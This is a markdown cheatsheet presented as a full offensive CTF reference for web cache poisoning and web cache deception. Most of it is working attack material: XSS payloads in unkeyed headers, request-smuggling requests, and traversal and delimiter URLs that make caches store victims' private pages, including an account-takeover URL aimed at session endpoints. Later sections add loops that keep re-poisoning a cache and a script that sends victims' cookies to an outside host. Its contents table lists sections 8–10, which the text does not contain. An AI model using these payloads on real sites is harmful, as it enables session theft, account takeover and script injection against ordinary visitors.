# Web Cache Poisoning & Deception — Master CTF Cheatsheet
> Full offensive reference · Every technique · Every bypass · Every parser trick
> Based on: PortSwigger research, "Gotta Cache 'em All" (Black Hat USA 2024), real-world bug bounty disclosures

---

## TABLE OF CONTENTS
1. [Core Concepts & Mental Model](#1-core-concepts--mental-model)
2. [Recon & Fingerprinting](#2-recon--fingerprinting)
   - 2.1 Detecting Cache Presence
   - 2.2 Mapping the Cache Key
   - 2.3 Identifying Unkeyed Inputs
   - 2.4 Understanding Cache Rules
3. [Web Cache Poisoning — Full Arsenal](#3-web-cache-poisoning--full-arsenal)
   - 3.1 Unkeyed Header Injection
   - 3.2 Host Header Poisoning
   - 3.3 Unkeyed Query String / Parameter
   - 3.4 Fat GET Requests
   - 3.5 Cache Poisoning via HTTP Request Smuggling
   - 3.6 Cache Poisoning via Response Splitting
   - 3.7 DOM-Based Cache Poisoning
   - 3.8 Poisoning via Vary Header Abuse
   - 3.9 Cache Key Normalization Poisoning
   - 3.10 Parser Delimiter Confusion (Poisoning side)
4. [Web Cache Deception — Full Arsenal](#4-web-cache-deception--full-arsenal)
   - 4.1 Classic Static Extension Trick
   - 4.2 Path Mapping Discrepancies
   - 4.3 Path Delimiter Confusion
   - 4.4 Origin Server Normalization Exploits
   - 4.5 Cache Server Normalization Exploits
   - 4.6 Encoded Slash / Traversal Tricks
   - 4.7 Wildcard Cache Deception (ChatGPT ATO pattern)
5. [CDN & Cache Behavior Matrix](#5-cdn--cache-behavior-matrix)
   - 5.1 CDN Path Normalization Table
   - 5.2 Backend Server Normalization Table
   - 5.3 Delimiter Handling Per Stack
6. [Advanced Techniques (Black Hat 2024 Research)](#6-advanced-techniques-black-hat-2024-research)
   - 6.1 Cache Key Confusion
   - 6.2 Hash Fragment Delimiter Poisoning
   - 6.3 Backslash Confusion (IIS + CDN)
   - 6.4 Redirect-to-Cache Escalation
   - 6.5 Multi-layer Cache Attacks
7. [CTF-Specific Tricks & Hard Patterns](#7-ctf-specific-tricks--hard-patterns)
   - 7.1 Cache Buster Strategy
   - 7.2 Timing the Cache
   - 7.3 Blind Cache Poisoning (OOB)
   - 7.4 CTF Bot Scenarios
   - 7.5 Hard Challenge Patterns (Real CTFs)
8. [Payload Delivery via Cache Poisoning](#8-payload-delivery-via-cache-poisoning)
9. [Quick Reference — One-Liners & Test Sequences](#9-quick-reference--one-liners--test-sequences)
10. [Tooling Commands](#10-tooling-commands)

---

## 1. Core Concepts & Mental Model

### Cache Poisoning vs Cache Deception

| | **Cache Poisoning** | **Cache Deception** |
|---|---|---|
| **Goal** | Serve malicious content TO victims | Steal private content FROM victim |
| **Who is the victim** | Users who request the poisoned page | The user whose session is tricked |
| **Attacker action** | Poison, then wait for bot/user to hit it | Send victim a crafted URL |
| **Requires user interaction** | No (except bot-based XSS) | Yes (victim must visit URL) |
| **Attack type** | Inject → serve to everyone | Trick cache to store private data |
| **CTF structure** | Admin bot visits page, XSS fires | Steal admin's cookie/API key |

### Cache Key Anatomy

```
Cache Key = METHOD + HOST + PATH + [selected query params] + [selected headers]
                                                ↑                    ↑
                                          keyed queries        usually Vary header

Everything NOT in the key = UNKEYED → invisible to cache, but seen by backend
```

```
Request:
GET /page?q=hello HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com     ← UNKEYED (not in cache key)
Accept-Language: en            ← depends on Vary header

Cache key:  GET /page?q=hello target.com
Unkeyed:    X-Forwarded-Host, Accept-Language (if not in Vary)
```

### Cache Storage Decision Flow

```
Request arrives at cache
    ↓
Is it a GET/HEAD? → No  → PASS THROUGH (POST/DELETE usually not cached)
    ↓ Yes
Does a cache rule match? (extension, path prefix, explicit rule)
    ↓ Yes
Is there a Cache-Control: no-store/private? → Yes → PASS THROUGH
    ↓ No restriction
STORE the response + map to cache key
```

---

## 2. Recon & Fingerprinting

### 2.1 Detecting Cache Presence

```
# Header indicators (most reliable):
X-Cache: HIT         ← Varnish, CDNs, custom
X-Cache: MISS
CF-Cache-Status: HIT ← Cloudflare
CF-Cache-Status: MISS
X-Drupal-Cache: HIT
X-Varnish: 12345     ← Varnish (single value = HIT, two values = MISS then HIT)
Age: 42              ← seconds since cached — non-zero = HIT
Cache-Control: public, max-age=3600
ETag: "abc123"       ← caching enabled

# CDN fingerprinting from response headers:
Server: cloudflare       → Cloudflare
Via: 1.1 varnish         → Varnish/Fastly
Via: 1.1 google          → GCP CDN
X-Amz-Cf-Id: ...         → Amazon CloudFront
X-Cache-Hits: 1          → nginx proxy_cache / Squid

# Test for caching by sending same request twice:
# First response: X-Cache: MISS
# Second response: X-Cache: HIT → caching confirmed
```

### 2.2 Mapping the Cache Key

**Goal: determine which parts of the request are keyed (affect cache key).**

```
# Test 1: Does changing a query param bypass the cache?
GET /page?q=a    → X-Cache: MISS
GET /page?q=b    → X-Cache: MISS  ← query string IS keyed
GET /page?q=a    → X-Cache: HIT   ← same key serves cached

# Test 2: Is the full query string keyed, or just specific params?
GET /page?q=hello&x=random1   → MISS
GET /page?q=hello&x=random2   → HIT  ← x= is UNKEYED

# Test 3: Is the port keyed?
GET /page HTTP/1.1 Host: target.com:80   → MISS
GET /page HTTP/1.1 Host: target.com      → HIT ← port unkeyed

# Test 4: Is the path case-sensitive in the key?
GET /Page  → MISS
GET /page  → HIT  ← path normalized in cache key

# Test 5: Are headers keyed (only via Vary)?
Vary: Accept-Encoding → Accept-Encoding is keyed
Vary: *               → all headers keyed (very rare)
Vary: (missing)       → no headers keyed beyond default
```

### 2.3 Identifying Unkeyed Inputs

These are your injection points for cache poisoning.

**Automated:**
```
Burp extension: Param Miner
Right-click → Extensions → Param Miner → Guess headers
→ Automatically probes hundreds of headers for reflection in response
```

**Manual header probe list:**
```
X-Forwarded-Host: CANARY
X-Forwarded-For: CANARY
X-Host: CANARY
X-Original-URL: CANARY
X-Rewrite-URL: CANARY
X-Forwarded-Proto: CANARY
X-Forwarded-Scheme: CANARY
X-Forwarded-Port: CANARY
X-Real-IP: CANARY
Forwarded: host=CANARY
Forwarded: for=CANARY
True-Client-IP: CANARY
Client-IP: CANARY
X-Client-IP: CANARY
X-HTTP-Host-Override: CANARY
Fastly-Orig-Host: CANARY
X-Cluster-Client-IP: CANARY
X-Original-Host: CANARY
X-Backend-Host: CANARY
Referer: CANARY
Origin: CANARY
User-Agent: CANARY
Accept-Language: CANARY
Accept: CANARY
X-Custom-IP-Authorization: CANARY
X-Originating-IP: CANARY
X-Remote-IP: CANARY
X-Remote-Addr: CANARY
X-ProxyUser-Ip: CANARY
```

**Manual query param probe:**
```
GET /page?RANDOM_PARAM=canary   → check if canary appears in response
GET /page?cb=canary&q=hello     → is cb= unkeyed?
GET /page                       → does removing params serve cached poisoned response?
```

### 2.4 Understanding Cache Rules

```
# Rule types (determines which responses get cached):

1. Extension-based:  *.js *.css *.png *.jpg *.ico *.woff *.svg → cached
2. Path-prefix:      /static/ /assets/ /images/ /public/ → cached
3. Response header:  Cache-Control: public → cached
4. Status code:      200, 203, 204, 206, 300, 301, 404, 405, 410, 414, 501

# CDN default cached extensions:
.js .css .png .jpg .jpeg .gif .ico .svg .woff .woff2 .ttf .eot .otf
.mp4 .webm .pdf .zip .gz

# CTF tip: if path ends in .js or .css, cache WILL store it regardless of content

# Cloudflare default cached extensions (bypass-relevant):
.3gp .asf .avi .bz2 .css .flv .gif .gz .ico .jpeg .jpg .js .mid .midi
.mkv .mp3 .mp4 .mpeg .mpg .ogg .ogv .png .rar .svg .tar .tif .tiff
.ttf .wasm .webm .webp .woff .woff2 .zip .7z
```

---

## 3. Web Cache Poisoning — Full Arsenal

### 3.1 Unkeyed Header Injection

The fundamental attack: inject payload via unkeyed header → backend reflects it → cache stores the poisoned response.

**X-Forwarded-Host → URL in response:**
```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com"></script><script>alert(document.cookie)</script>//

# If backend generates URL like:
<script src="https://[X-Forwarded-Host]/resources/js/tracking.js">
# → becomes:
<script src="https://evil.com"></script><script>alert(document.cookie)</script>//.../tracking.js">
```

**X-Forwarded-Host → Open Redirect injection:**
```http
GET /login HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# If backend redirects to: https://[X-Forwarded-Host]/dashboard
# → cached redirect sends all visitors to evil.com
```

**X-Forwarded-Scheme + X-Forwarded-Host combo (redirect chain):**
```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: evil.com

# Some backends: if not https → redirect to https://[X-Forwarded-Host]/
# → poisoned 301 cached → all visitors redirect to evil.com
```

**Accept-Language → reflected in page/endpoint:**
```http
GET / HTTP/1.1
Host: target.com
Accept-Language: en</title><script>alert(1)</script>

# If Accept-Language reflected in HTML without encoding:
<html lang="en</title><script>alert(1)</script>">
```

**X-Original-URL / X-Rewrite-URL (path override):**
```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin

# Some frameworks (Laravel, Symfony) honor this header
# Cache key = GET / → but backend serves /admin response
# → cache stores admin page under / key
```

**User-Agent (rare but real):**
```http
GET /page HTTP/1.1
Host: target.com
User-Agent: "><script>alert(1)</script>

# If User-Agent reflected in page (e.g., "You are using: [UA]")
# AND User-Agent is not in cache key
```

### 3.2 Host Header Poisoning

```http
# Classic: Host reflected in response
GET / HTTP/1.1
Host: evil.com

# Dual-Host (some parsers take first, cache uses second):
GET / HTTP/1.1
Host: target.com
Host: evil.com

# Port as injection point:
GET / HTTP/1.1
Host: target.com:80"><script>alert(1)</script>

# If app generates: <link href="//[HOST]/style.css">
# Injects: <link href="//target.com:80"><script>alert(1)</script>/style.css">

# Subdomain confusion:
GET / HTTP/1.1
Host: target.com.evil.com

# Loopback trick (if Host parsed as user@host):
GET / HTTP/1.1
Host: evil.com@target.com

# Absolute URL in request line (overrides Host in some stacks):
GET http://evil.com/ HTTP/1.1
Host: target.com

# Cache key uses Host header → serves for all requests to target.com/
# Backend uses request line → fetches from evil.com
```

### 3.3 Unkeyed Query String / Parameter

**Entire query string unkeyed:**
```http
GET /page?evil_param="><script>alert(1)</script> HTTP/1.1
Host: target.com

# Cache key: GET /page target.com
# Backend sees: /page?evil_param=...  and reflects it
# All visitors to /page receive poisoned response
```

**Specific parameter unkeyed (common in CDN configs):**
```http
# utm_* params often excluded from cache key:
GET /page?utm_source=evil"><script>alert(1)</script> HTTP/1.1
Host: target.com

# Cache key: GET /page target.com (utm_source excluded)
# Backend reflects utm_source → XSS stored in cache

# Other commonly unkeyed params:
?ref=  ?source=  ?medium=  ?campaign=  ?fbclid=  ?gclid=
?_ga=  ?mc_eid=  ?trk=  ?igshid=  ?cb=  ?cachebuster=
```

**Unkeyed query injection with parameter override:**
```http
# Fat GET — query param AND body param with same name:
GET /page?param=goodvalue HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

param=evil_value

# Some backends: body param overrides query param
# Cache key: GET /page?param=goodvalue (body unkeyed)
# Response reflects evil_value from body
# Cached under goodvalue key → all requests to ?param=goodvalue get poisoned
```

### 3.4 Fat GET Requests

Cache uses GET method → ignores body. Backend honors body as parameter override.

```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

callback=alert(document.cookie)//

# Cache key: GET /js/geolocate.js?callback=setCountryCookie
# Backend reflects body's callback value in JSONP response:
# alert(document.cookie)//({"country":"US"})
# → All requests to ?callback=setCountryCookie receive XSS
```

### 3.5 Cache Poisoning via HTTP Request Smuggling

When a front-end cache + back-end server pair is vulnerable to HTTP desync.

**CL.TE smuggling → poison cache:**
```http
# Poison request (sent once):
POST / HTTP/1.1
Host: target.com
Content-Length: 60
Transfer-Encoding: chunked

0

GET /poison HTTP/1.1
Host: target.com
Content-Length: 15

x=injected

# The smuggled GET /poison request is queued in backend
# Next legitimate GET / request from cache fetch gets the /poison response
# Cache stores /poison response under / key
```

**TE.CL variant:**
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

5c
GET /admin HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=
0


# Smuggled GET /admin → response cached under / key
```

**H2.CL + cache poisoning:**
```
# HTTP/2 → HTTP/1.1 downgrade
:method POST
:path /
Content-Length: 0

GET /evil HTTP/1.1
Host: target.com
Content-Length: 15

x=injected
```

### 3.6 Cache Poisoning via HTTP Response Splitting

```http
# If header value is reflected in a response header without sanitization:
GET /setlang?lang=en HTTP/1.1
Host: target.com

# If response sets: Set-Cookie: lang=en
# Inject CRLF to add a second response:
GET /setlang?lang=en%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script> HTTP/1.1

# Cache stores the injected 200 response
```

### 3.7 DOM-Based Cache Poisoning

The poisoned header value ends up in a JavaScript variable rather than direct HTML:

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# Response:
<script>
  var trackingData = {"host": "evil.com"};  ← injected
  loadScript("https://" + trackingData.host + "/track.js");  ← DOM sink
</script>
```

```http
# Inject into script src generation:
X-Forwarded-Host: evil.com/malicious.js?

# Response:
<script src="https://evil.com/malicious.js?/tracking.js"></script>
```

**DOM sinks to look for when X-Forwarded-Host is reflected:**
```javascript
document.write("...[INJECTED]...")
innerHTML = "...[INJECTED]..."
location.href = "...[INJECTED]..."
src = "...[INJECTED]..."
eval("...[INJECTED]...")
setTimeout("...[INJECTED]...")
```

### 3.8 Poisoning via Vary Header Abuse

```
# Vary: User-Agent → UA is part of cache key
# Poison for a specific UA (e.g., Googlebot):
GET / HTTP/1.1
Host: target.com
User-Agent: Googlebot
X-Forwarded-Host: evil.com

# All subsequent Googlebot requests get poisoned response

# Vary: Cookie → cookies are keyed (authenticated cache)
# Usually prevents global poisoning, but:
# If session cookie is the ONLY differentiator, poison via unkeyed non-session headers

# Vary: Origin → CORS responses keyed by origin
GET /api/data HTTP/1.1
Host: target.com
Origin: https://evil.com
X-Forwarded-Host: evil.com

# If ACAO: * is returned → poisoned for all origins
```

### 3.9 Cache Key Normalization Poisoning

When the cache normalizes the key but the backend doesn't (or vice versa):

```
# Cache normalizes /PAGE → /page (case-insensitive key)
# Backend treats /PAGE and /page as different routes

GET /PAGE HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# Cache key: /page (normalized)
# Backend serves /PAGE response (different content) with injected header
# → All requests to /page (normal case) get poisoned response

# Encoded path normalization:
GET /pa%67e HTTP/1.1    # %67 = 'g'
# Cache decodes: /page
# Backend receives: /pa%67e

# Double encoding:
GET /pa%2567e HTTP/1.1  # %25 = '%', so %2567 decodes to %67
# Cache: /pa%67e (first decode)
# Backend: /page (second decode)
```

### 3.10 Parser Delimiter Confusion (Poisoning Side)

When cache and backend disagree on path delimiters:

```
# Hash (#) as delimiter — Azure CDN normalizes path at #:
GET /static#/../sensitive-endpoint HTTP/1.1

# Cache key: /static (stops at #, normalizes to /static)
# Backend: /static/../sensitive-endpoint → /sensitive-endpoint
# Poison /static cache entry with content from /sensitive-endpoint

# Semicolon (;) as matrix parameter:
GET /page;.js HTTP/1.1
# Java frameworks (Spring, Tomcat): ; starts matrix params → serves /page
# Cache: sees /page;.js → applies .js rule → caches
# Poisoned: /page;.js cached with /page's dynamic response

# Question mark (?) in path segment:
GET /static?/../../admin HTTP/1.1
# Cache: static resource (has static prefix)
# Backend: resolves as path traversal

# Null byte:
GET /page%00.js HTTP/1.1
# Cache: sees .js extension → caches
# Backend: %00 truncates → serves /page (dynamic)
```

---

## 4. Web Cache Deception — Full Arsenal

### 4.1 Classic Static Extension Trick

Send victim to a URL where path ends in static extension but backend ignores the suffix:

```
# Basic pattern:
https://target.com/my-account/anything.css
https://target.com/my-account/anything.js
https://target.com/my-account/anything.png
https://target.com/api/private-data/x.jpg

# If backend routing ignores suffix after the real endpoint:
# → serves /my-account content (with victim's private data)
# → cache sees .css/.js → stores it as static
# Attacker fetches same URL → gets cached private response
```

**Extension list to try:**
```
.css .js .jpg .jpeg .png .gif .ico .svg .woff .woff2
.ttf .eot .otf .pdf .zip .tar .gz .json .xml .txt
.map .min.js .min.css .bundle.js .chunk.js
```

### 4.2 Path Mapping Discrepancies

**REST-style routing (ignores extra segments):**
```
# Flask/Django/Express often route based on first matching pattern
# /user/profile → serves profile page
# /user/profile/nonexistent.css → ALSO serves profile page (no 404)
# Cache: .css extension → stores it

https://target.com/user/profile/x.css
https://target.com/api/v1/user/nonexistent.js
https://target.com/admin/dashboard/anything.png
```

**Ruby on Rails (wildcard routes):**
```
# Rails: route.rb might have: get '/profile/*path', to: 'profiles#show'
# → any path under /profile/* serves profile
https://target.com/profile/x.css
```

**Spring MVC (AntPathMatcher):**
```
# @RequestMapping("/account") matches /account.anything in some configs
https://target.com/account.css
https://target.com/account.js
# Spring ignores the extension suffix → serves /account content
```

### 4.3 Path Delimiter Confusion

**Semicolon `;` — Java/Node interpret as start of matrix params:**
```
https://target.com/my-account;evil.css

# Java (Tomcat/Spring): /my-account;evil.css → serves /my-account
# Cache: sees .css → stores as static
# Attacker reads cached victim response

# Other targets for semicolon:
https://target.com/api/user;x.js
https://target.com/dashboard;x.png
```

**Null byte `%00` — truncates path at backend:**
```
https://target.com/my-account%00.css

# Some backends: %00 ends the path → serves /my-account
# Cache: full URL has .css → stores it
```

**Question mark `?` confusion (rare - when not stripped):**
```
https://target.com/my-account?.css
https://target.com/my-account?.js

# Origin doesn't normalize ? in path  
# Cache sees path ending in .css or .js → caches
# Backend serves /my-account (? is query start)
```

**Encoded delimiters:**
```
# URL-encoded semicolon:
https://target.com/my-account%3bx.css      # %3b = ;

# URL-encoded dot:
https://target.com/my-account%2ejs         # %2e = .
# Backend decodes → /my-accountjs (no extension!)
# But if cache doesn't decode → sees .js → stores

# Double-encoded:
https://target.com/my-account%253b.css     # %25 → %, then %3b → ;
```

**Newline and special chars:**
```
https://target.com/my-account%0a.css       # newline
https://target.com/my-account%09.css       # tab
https://target.com/my-account%0d.css       # carriage return
```

### 4.4 Origin Server Normalization Exploits

When the origin server (not cache) resolves path traversals:

```
# Target: /resources is a static dir that gets cached
# Goal: trick cache to store /my-account under /resources

# Origin resolves /resources/../my-account → /my-account
# Cache doesn't resolve dot-segments → sees /resources/../my-account
# Cache rule: starts with /resources → stores it!

Payload:
https://target.com/resources/../my-account

# URL encode the ../ to prevent browser resolution:
https://target.com/resources/%2e%2e/my-account      # %2e = .
https://target.com/resources/%2e%2e%2fmy-account    # %2f = /
https://target.com/resources/..%2fmy-account

# Double-encode (bypass first decode):
https://target.com/resources/%252e%252e/my-account  # double-encoded ../

# Other static dirs to use as cache anchor:
/static/../my-account
/assets/../my-account
/images/../my-account
/public/../api/profile
/js/../admin
/css/../user/settings
```

### 4.5 Cache Server Normalization Exploits

When the cache server resolves encoded paths but the origin doesn't:

```
# Cache decodes /resources/%2e%2e/my-account → /my-account
# Cache key: /my-account (normalized)
# Cache rule: /my-account is NOT a static rule → would normally not cache

# BUT: if cache normalizes BEFORE applying rules, and origin uses delimiters:
# Use a delimiter that origin treats as end-of-path but cache ignores

# Payload pattern:
/my-account<DELIMITER><STATIC_PATH>

# Example with ? as delimiter (origin stops at ?):
https://target.com/my-account?.css
# Origin: serves /my-account (? starts query, .css is query)
# Cache: sees URL ending in .css → applies extension rule → STORES

# Example with # (hash — not sent to server, so must be encoded):
# Raw # is stripped by browser → must URL encode as %23
https://target.com/resources/%23/../my-account
# Cache: decodes %23 → sees /resources/#/../my-account → normalizes to /resources/
# BUT: origin receives /resources/%23/../my-account
# If origin does NOT decode %23: serves /resources/%23/../my-account (404 or default)

# Refined: cache decodes, origin uses %23 as literal path segment, resolves ../
# This is very server-dependent → brute force delimiter chars
```

**Delimiter brute force list** (test each against target/cache combo):
```
; ? # % . , ~ ! @ $ ^ & * ( ) + = { } | [ ] < >
%00 %09 %0a %0d %20 %23 %25 %2e %2f %3b %3f %40
```

### 4.6 Encoded Slash / Traversal Tricks

**ChatGPT / Cloudflare pattern (wildcard deception):**
```
# Cloudflare: does NOT decode %2f (%2f = encoded /)
# Nginx: DOES decode %2f → resolves path
# So %2f-based path traversal passes CDN unresolved, resolved by Nginx

https://target.com/share/%2F..%2Fapi/auth/session
#                         ↑ Cloudflare sees: /share/..%2Fapi/auth/session
#                           → no cache rule match → passes to origin
# Nginx sees: /share/../api/auth/session → /api/auth/session

# With cache buster (for testing):
https://target.com/share/%2F..%2Fapi/auth/session?cache_buster=123

# To make CDN CACHE it, need the URL to match a cache rule:
# E.g., if /share/* is cached:
https://target.com/share/%2F..%2Fapi/auth/session
# CDN: matches /share/ → stores
# Origin: resolves to /api/auth/session → returns auth token

# Full ATO payload sent to victim:
https://target.com/share/%2F..%2Fapi/auth/session?x=abc123
```

**Nginx double-slash normalization:**
```
https://target.com//my-account
https://target.com/static//../../my-account
# Nginx: //path → /path (merges double slashes)
# Some caches: don't normalize → different cache key
```

**Backslash (IIS-specific):**
```
https://target.com/static\..\..\my-account
https://target.com/static%5c..%5c..%5cmy-account   # %5c = \
# IIS: treats \ as / → path traversal
# Cache: doesn't convert backslash → sees path as /static\...
# Cache key differs from /my-account → stores under static rule
```

### 4.7 Wildcard Cache Deception

When a single exploit URL works for ANY sensitive endpoint:

```
# Pattern: URL-encoded path traversal that CDN doesn't normalize
# Victim visits: https://target.com/CACHED_PATH/%2F..%2F<SENSITIVE_ENDPOINT>
# CDN: applies CACHED_PATH rule → stores
# Origin: resolves %2F..%2F → serves SENSITIVE_ENDPOINT with victim's auth

# Works for any sensitive endpoint:
https://target.com/share/%2F..%2Fapi/auth/session     # auth token
https://target.com/share/%2F..%2Fapi/user/profile     # user data
https://target.com/share/%2F..%2Fapi/payment/cards    # payment info
https://target.com/share/%2F..%2Fadmin/dashboard      # admin panel

# To attack admin bot (CTF):
# 1. Identify admin bot auth endpoint: /api/admin/token
# 2. Craft URL: /cached/%2F..%2Fapi/admin/token
# 3. Embed in page bot visits (img src, link, etc.)
# 4. Retrieve cached response
```

---

## 5. CDN & Cache Behavior Matrix

### 5.1 CDN Path Normalization Table

| CDN | Decodes `%2f` | Normalizes `../` | Treats `\` as `/` | Strips `?fragment` |
|-----|--------------|-----------------|-------------------|-------------------|
| Cloudflare | ❌ No | ❌ No | ❌ No | ❌ No (cached) |
| Fastly | ❌ No | ❌ No | ❌ No | N/A |
| Google Cloud CDN | ❌ No | ❌ No | ❌ No | N/A |
| Amazon CloudFront | ❌ No | ❌ No | ❌ No | N/A |
| Azure CDN | ✅ Yes | ✅ Yes | ✅ Yes | ✅ Yes (at `#`) |
| Akamai | Configurable | Configurable | ❌ No | N/A |
| Nginx (proxy_cache) | ✅ Yes | ✅ Yes | ❌ No | N/A |
| Varnish | Configurable | ❌ No | ❌ No | N/A |
| Squid | ✅ Yes | ✅ Yes | ❌ No | N/A |

### 5.2 Backend Server Normalization Table

| Server | Decodes `%2f` | Resolves `../` | Treats `\` as `/` | Delimiter: `;` | Delimiter: `?` |
|--------|--------------|----------------|-------------------|----------------|----------------|
| Nginx | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| Apache | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| IIS | ✅ Yes | ✅ Yes | ✅ Yes | ❌ No | ✅ Yes |
| OpenLiteSpeed | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| Tomcat | ✅ Yes | ✅ Yes | ❌ No | ✅ Yes (matrix) | ✅ Yes |
| Spring MVC | ✅ Yes | ✅ Yes | ❌ No | ✅ Yes | ✅ Yes |
| Flask (Werkzeug) | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| Express (Node) | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| PHP-FPM + Nginx | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |
| Rails | ✅ Yes | ✅ Yes | ❌ No | ❌ No | ✅ Yes |

### 5.3 Delimiter Handling Per Stack

```
# Java (Tomcat/Spring) — semicolon as matrix param delimiter:
/path;param=value  → /path (serves /path, ignores ;param=value)

# Python (Flask/Django) — no special delimiter beyond ? and #:
/path.ext → 404 if no route for .ext

# Node.js (Express) — similar to Python:
/path.ext → 404 unless explicit route

# .NET (IIS + ASP.NET) — multiple delimiters:
/path.ext   → may serve /path (extension stripping in IIS)
/path\x     → IIS normalizes to /path/x
/path%00x   → null byte truncation (older versions)

# PHP (Apache mod_rewrite) — PATH_INFO:
/path/extra.php → some configs use PATH_INFO → serves /path

# Rails (ActiveDispatch):
/path.format → serves /path with format = .format (often ignored)
/path.html   → tries html format
/path.json   → tries json format → different response!
```

---

## 6. Advanced Techniques (Black Hat 2024 Research)

### 6.1 Cache Key Confusion

```
# When cache normalizes key differently than it stores responses:

# Normalized key: /page
# Actual stored under: /Page (case preserved in storage)
# → Request for /page serves /Page's response

# Encoded key mismatch:
# Cache key: /pa%67e (raw, not decoded)
# Stored response: from /page (decoded)
# → /pa%67e hits same cache entry as /page
# → Inject via /page, served when /pa%67e requested (or vice versa)

# Port stripping:
# Cache strips port → :80 and :443 map to same key
# Backend uses port → different virtual host behavior
# GET /page Host: target.com:80  →  cache key: /page target.com
# GET /page Host: target.com     →  same cache key → same response served

# Query string normalization:
GET /page?a=1&b=2  ← normal user
GET /page?b=2&a=1  ← attacker (if cache sorts params) → same key
# Attacker can poison with different param order
```

### 6.2 Hash Fragment Delimiter Poisoning

```
# Azure CDN normalizes at # (hash):
# GET /page#suffix → cache key: /page
# Backend only receives: /page (browser strips #)
# BUT if you URL-encode the hash:

GET /page%23.js HTTP/1.1    # %23 = #
# Azure: normalizes at # → key: /page
# Applies extension rule for .js (from suffix after #)
# → stores /page response under /page cache key

# Full exploit:
GET /admin%23.js HTTP/1.1
# Azure cache: key = /admin, matches .js rule → stores
# Backend: receives /admin%23.js or /admin → serves admin page
# All visitors to /admin get the cached/poisoned response

# Variation for deception:
GET /my-account%23.js HTTP/1.1
# If Azure CDN: stores my-account response under .js rule
# Attacker fetches GET /my-account%23.js → gets victim's cached response
```

### 6.3 Backslash Confusion (IIS + CDN)

```
# IIS converts backslash to forward slash
# CDNs typically do NOT convert backslash

GET /static\..\..\my-account HTTP/1.1
# CDN: /static\..\..\ → matches /static prefix → stores
# IIS: converts \ → / → /static/../../my-account → /my-account

GET /static%5c..%5c..%5cmy-account HTTP/1.1    # %5c = \
# Same behavior via URL encoding
# Cache: static rule hit (sees /static at start)
# IIS: decodes %5c → \, converts → /, resolves → /my-account
```

### 6.4 Redirect-to-Cache Escalation

```
# Target has open redirect:
GET /redirect?url=//evil.com HTTP/1.1
→ 302 Location: //evil.com

# Normally: 302 not stored in cache
# BUT: if cache key normalization discrepancy:

# Cache key: /redirect (after normalization of ?url=...)
# Backend responds with 302 containing evil.com
# Some caches store 301/302 responses!
# → All visitors to /redirect get redirected to evil.com

# Check if 301 is cached (permanent redirects often auto-cached):
GET /redirect?url=//evil.com HTTP/1.1
→ 301 Location: //evil.com    ← if 301, definitely cached

# CDN behavior:
# Cloudflare: caches 301 with Cache-Control: public
# Fastly: caches 301/302 by default for some time
```

### 6.5 Multi-Layer Cache Attacks

```
# Architecture: User → CDN1 → CDN2 → Load Balancer → Backend
# Each layer has its own cache key and rules

# Layer-specific poisoning:
# Poison CDN2 from CDN1's perspective (attacker → CDN1 → CDN2 poisoned)
# CDN2 then serves poisoned response to CDN1's cache
# CDN1 caches the poisoned response from CDN2
# → Full propagation

# Different keys per layer:
# CDN1 key: {host, path, accept-encoding}
# CDN2 key: {host, path, x-forwarded-host}

# X-Forwarded-Host: keyed in CDN2 but not CDN1
# → Poison CDN2 by injecting X-Forwarded-Host
# → CDN1 serves poisoned CDN2 response (unaware of XFH)

# VCL/ESI injection (Varnish/Fastly):
# If ESI tags are processed:
<esi:include src="http://evil.com/evil.js"/>
# → When cached response is served, ESI includes evil.js
```

---

## 7. CTF-Specific Tricks & Hard Patterns

### 7.1 Cache Buster Strategy

**Always use a cache buster during testing** — prevents poisoning other players.

```
# Add unique param to test without affecting main cache:
GET /page?cb=<RANDOM_STRING> HTTP/1.1

# Verify it's a cache miss:
# Response: X-Cache: miss
# Now add your malicious header
# Response should be: X-Cache: miss (first time, stores)
# Repeat: X-Cache: hit (confirms stored)

# Remove cache buster for the REAL attack:
GET /page HTTP/1.1
X-Forwarded-Host: evil.com
# → Poisons /page for all users

# CTF tip: use your username or team as buster to identify your attacks:
?cb=TEAMNAME_1, ?cb=TEAMNAME_2, etc.
```

### 7.2 Timing the Cache

```
# Cache TTL matters — you must keep poisoning during bot visit window

# Strategy 1: Pre-poison, hope bot visits within TTL
# Strategy 2: Keep sending poison requests in a loop

# Python loop:
while True:
    r = requests.get('https://target.com/', headers={'X-Forwarded-Host': 'evil.com'})
    print(r.headers.get('X-Cache'), r.headers.get('Age'))
    time.sleep(0.5)

# Bash loop:
while true; do
  curl -s -H "X-Forwarded-Host: evil.com" https://target.com/ | grep -i "x-cache"
  sleep 1
done

# Check Age header: Age: 0 = just cached, Age: 60 = 60s since caching
# If TTL = 30s and Age = 25 → poison again immediately
```

### 7.3 Blind Cache Poisoning (OOB)

When you can't see the response effect directly:

```
# Use Burp Collaborator / interactsh as the injected host:
X-Forwarded-Host: YOUR.burpcollaborator.net

# If backend fetches from the injected host (SSRF + cache poisoning):
# → You receive a request on Collaborator
# → Confirms unkeyed header injection AND SSRF potential

# DNS-based blind confirmation:
X-Forwarded-Host: proof.YOUR.burpcollaborator.net

# Bot XSS with OOB:
# evil.com hosts: <script>fetch('https://COLLABORATOR/?c='+document.cookie)</script>
# Inject X-Forwarded-Host: evil.com in cached resource
# When bot visits → loads evil.js → exfils cookie to Collaborator
```

